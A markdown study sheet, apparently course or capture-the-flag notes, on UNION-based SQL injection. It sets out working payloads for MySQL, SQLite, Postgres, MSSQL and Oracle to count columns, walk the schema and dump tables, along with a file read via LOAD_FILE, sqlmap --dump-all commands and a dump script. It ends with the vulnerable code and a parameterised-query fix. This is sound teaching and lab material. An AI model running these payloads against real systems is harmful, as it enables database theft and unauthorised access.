# UNION-based SQLi (query results are printed on the page)

**Signs**: what the query returns is shown (product list, search results, a detail page like
`/photo/3`). Hint "count the columns", "what else is on the shelf".

**Idea**: glue a second `SELECT` you control onto theirs with `UNION`. The page prints its rows,
so it prints yours too. Rules: **same number of columns** as their query, and (Postgres/MSSQL/
Oracle) **compatible types**.

**P** = the start of your payload, a value that closes their string and matches **no rows** (so
only your row shows):

| Context | P | End |
|---|---|---|
| `WHERE id=<you>` (number) | `0` | `-- -` (MySQL) / `--` |
| `WHERE name='<you>'` | `zzz'` | same |
| `WHERE name LIKE '%<you>%'` | `zzz'` | same |
| in a URL path `/photo/<you>` | `0` + URL-encode spaces as `%20` | same |

---

## Step 1 — count the columns (N)

| Send | You see | Means |
|---|---|---|
| `P ORDER BY 1-- -` | normal page | ≥1 column, keep going |
| `P ORDER BY 2-- -`, `3`, `4`, … | normal page | keep going |
| `P ORDER BY 5-- -` | error / empty / 500 | **N = 4** (the last one that worked) |

Errors that confirm "too many": MySQL `Unknown column '5' in 'order clause'` · SQLite
`1st ORDER BY term out of range - should be between 1 and 4` (tells you N directly!) · Postgres
`ORDER BY position 5 is not in select list` · MSSQL `The ORDER BY position number 5 is out of range`
· Oracle `ORA-01785`.

`ORDER BY` blocked? Add NULLs until it stops erroring: `P UNION SELECT NULL-- -`,
`P UNION SELECT NULL,NULL-- -`, … Error while wrong: `The used SELECT statements have a different
number of columns` (MySQL) / `SELECTs to the left and right of UNION do not have the same number of
result columns` (SQLite) / `each UNION query must have the same number of columns` (Postgres).

## Step 2 — find which columns are printed

```sql
P UNION SELECT 'c1','c2','c3','c4'-- -         -- one value per column, N values
```
| You see | Means |
|---|---|
| `c2` and `c4` appear on the page | columns 2 and 4 are visible → put your data **there** |
| error `UNION types text and integer cannot be matched` (Postgres) / `Conversion failed` (MSSQL) | that column is a number: use `NULL` there instead (`NULL,'c2',NULL,'c4'`) |
| 500 in only some positions | the app uses that column as an int/image/url: leave a number or `NULL` there |
| Oracle: `ORA-00923: FROM keyword not found` | add `FROM dual`: `P UNION SELECT 'c1','c2',… FROM dual--` |

Below, **V** = a visible column; the other columns stay `NULL`/numbers. Examples assume N=4,
V = column 2.

## Step 3 — walk the schema (output of each step → input of the next)

### MySQL / MariaDB
| Step | Send | You see (in column V) | Take |
|---|---|---|---|
| a | `P UNION SELECT 1,database(),3,4-- -` | `appdb` | DB name (optional) |
| b | `P UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -` | `products,vault` | secret-looking table → **T** |
| c | `P UNION SELECT 1,GROUP_CONCAT(column_name),3,4 FROM information_schema.columns WHERE table_name='T'-- -` | `id,item,secret` | column(s) → **C** |
| d | `P UNION SELECT 1,GROUP_CONCAT(C SEPARATOR ' \| '),3,4 FROM T-- -` | `flag{…}` | done |

### SQLite
| Step | Send | You see | Take |
|---|---|---|---|
| a | `P UNION SELECT 1,sqlite_version(),3,4--` | `3.45.1` | confirms SQLite |
| b | `P UNION SELECT 1,group_concat(name),3,4 FROM sqlite_master WHERE type='table'--` | `photos,vault` | **T** |
| c | `P UNION SELECT 1,sql,3,4 FROM sqlite_master WHERE name='T'--` | `CREATE TABLE vault (id INTEGER, item TEXT, secret TEXT)` | columns are in the CREATE statement → **C** |
| d | `P UNION SELECT 1,group_concat(C),3,4 FROM T--` | `flag{…}` | done |

### PostgreSQL
| Step | Send | You see | Take |
|---|---|---|---|
| a | `P UNION SELECT NULL,current_database(),NULL,NULL--` | `appdb` | |
| b | `P UNION SELECT NULL,string_agg(table_name,','),NULL,NULL FROM information_schema.tables WHERE table_schema='public'--` | `products,vault` | **T** |
| c | `P UNION SELECT NULL,string_agg(column_name,','),NULL,NULL FROM information_schema.columns WHERE table_name='T'--` | `id,secret` | **C** |
| d | `P UNION SELECT NULL,string_agg(C::text,','),NULL,NULL FROM T--` | `flag{…}` | done |

### MSSQL
| Step | Send | You see | Take |
|---|---|---|---|
| a | `P UNION SELECT NULL,DB_NAME(),NULL,NULL--` | `appdb` | |
| b | `P UNION SELECT NULL,STRING_AGG(name,','),NULL,NULL FROM sys.tables--` | `products,vault` | **T** |
| c | `P UNION SELECT NULL,STRING_AGG(column_name,','),NULL,NULL FROM information_schema.columns WHERE table_name='T'--` | `id,secret` | **C** |
| d | `P UNION SELECT NULL,CAST(C AS nvarchar(4000)),NULL,NULL FROM T--` | `flag{…}` | done |

### Oracle
| Step | Send | You see | Take |
|---|---|---|---|
| b | `P UNION SELECT NULL,LISTAGG(table_name,',') WITHIN GROUP (ORDER BY 1),NULL,NULL FROM user_tables--` | `PRODUCTS,VAULT` | **T** (uppercase) |
| c | `P UNION SELECT NULL,LISTAGG(column_name,',') WITHIN GROUP (ORDER BY 1),NULL,NULL FROM all_tab_columns WHERE table_name='T'--` | `ID,SECRET` | **C** |
| d | `P UNION SELECT NULL,C,NULL,NULL FROM T--` | `flag{…}` | done |

**Only one row of results is printed?** Concatenate everything into one value (the
`GROUP_CONCAT`/`string_agg` above), or page with `LIMIT 1 OFFSET 0`, `OFFSET 1`, …
(`LIMIT n,1` in MySQL, `OFFSET n ROWS FETCH NEXT 1 ROWS ONLY` in MSSQL/Oracle).

**Your row doesn't show but no error?** The original row is shown first: make P match nothing
(`0`, `-1`, `zzz'`), or append `LIMIT 1 OFFSET 1` logic by ordering yours first.

## LIKE search boxes (`WHERE customer LIKE '%<you>%'`)
- `'` alone → 500; `%' -- -` → **every** row (you closed the LIKE early) → confirmed.
- Start with `zzz'` so the original query matches **nothing**: `' UNION …` shows all real rows
  first and your row is at the **end** of the list (scroll down!).
- Visible columns = the table columns (`#`, customer, branch, status) → put values in all of them
  at first: `zzz' UNION SELECT 'c1','c2','c3','c4'-- -`.

## Don't stop at the schema — dump everything (the flag hides in "notes", "secrets", "vault", a role-only row…)
After step 3b you have the table list. Do **every** table, not only the one that "looks" right:
```sql
-- MySQL/MariaDB: all tables + columns of this DB in ONE request
zzz' UNION SELECT 1,GROUP_CONCAT(table_name,'.',column_name SEPARATOR ' '),3,4 FROM information_schema.columns WHERE table_schema=database()-- -
-- then one request per table (CONCAT_WS joins columns, NULLs skipped)
zzz' UNION SELECT 1,GROUP_CONCAT(CONCAT_WS('|',id,author,body) SEPARATOR ' ;; '),3,4 FROM notes-- -
-- other databases on the same server (flag DB?)
zzz' UNION SELECT 1,GROUP_CONCAT(schema_name),3,4 FROM information_schema.schemata-- -
-- grep a whole DB for the flag without knowing where: try LOAD_FILE too
zzz' UNION SELECT 1,LOAD_FILE('/flag/flag'),3,4-- -
```
MySQL cuts `GROUP_CONCAT` at **1024 chars** → long tables: `LIMIT 0,1`, `LIMIT 1,1`, … per row.
Script that does all of it (tables → columns → all rows, pages long MySQL results):
```bash
python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all -c "session=<cookie>"
python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all --schema otherdb -c …
```
Still no flag in the data? The flag is then **behind a login/role**: use the dumped
users/hashes/roles to log in as the right user (crack, or forge a row:
[auth-bypass → "Bad password." section](auth-bypass.md)), and open the
role-only pages (approvals, admin).

## In a URL path
`/photo/0 UNION SELECT 1,item,3,secret FROM vault--` → encode:
`/photo/0%20UNION%20SELECT%201%2Citem%2C3%2Csecret%20FROM%20vault--`
(`curl --path-as-is` if `..`/odd characters get normalized).

## With sqlmap (standard tool)
`--technique=U` = UNION only. It counts the columns and finds the visible one by itself.
```bash
sqlmap -u "$T/photo/1*" --technique=U --batch --tables                 # path input: * marks it
sqlmap -u "$T/photo/1*" --technique=U --batch -T vault --dump
sqlmap -u "$T/search?q=a" -p q --technique=U --batch --dump-all --exclude-sysdbs   # every table
```
- Logged in: `--cookie "session=<cookie>"`. POST form: `--data "q=a"`. JSON: `--data '{"q":"a*"}'`.
- Already know N? `--union-cols=4`. sqlmap misses the LIKE context? `--prefix "zzz'" --suffix "-- -"`.
- More (forms, JSON, headers, `-r` request file): [tools/sqlmap.md](../tools/sqlmap.md).

## Script
Finds N, the visible column and runs your query (or lists tables):
```bash
python scripts/sqli/union_dump.py "$T/photo/{}" --tables --dbms sqlite
python scripts/sqli/union_dump.py "$T/photo/{}" --dbms sqlite --query "SELECT sql FROM sqlite_master WHERE name='vault'"
python scripts/sqli/union_dump.py "$T/photo/{}" --dbms sqlite --query "SELECT group_concat(secret) FROM vault"
python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --tables
```
Same order as the manual steps: `--tables` → read T → `--query` for the columns → `--query` for
the data. `--data` for POST forms, `--json` for JSON/GraphQL bodies.

Seen in: midterm `mt3` (Loans: LIKE search, 4 columns, tables `employees`/`notes`/`loans` →
[playbook](../challenges/midterm-2026/mt3-loans/README.md)), `sqli3` (PhotoVault: `/photo/<id>` 4 columns, `vault` table), `sqli7` (UNION row whose
URL the app fetches → [out-of-band](out-of-band.md)), DVWA "SQL Injection".

## Why it happens
The program builds the SQL **text** by gluing user input into it, so the database parses
part of the input as SQL code. The quote/number you send ends the "data" part early and the rest
is executed. Here the page prints the rows the query returns, so a second `SELECT` glued on with
`UNION` has its row printed too — including tables the app never meant to show.
```python
@app.get("/photo/<pid>")                    # no <int:...> → any text reaches the query
def photo(pid):
    row = db.execute(f"SELECT id,title,file,descr FROM photos WHERE id = {pid}").fetchone()
    return render("photo.html", row=row)     # pid = "0 UNION SELECT 1,2,3,secret FROM vault--"
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Validate the type (`/photo/<int:pid>`, `int(pid)`), least-privilege DB user (can't read `vault`).

**Explain it (exam)**: "UNION-based SQL injection (CWE-89): numeric id concatenated into the query;
`ORDER BY n` gave 4 columns, `UNION SELECT` appended a row with data from `vault` that the page
rendered. Fix: parameterised query and integer validation."
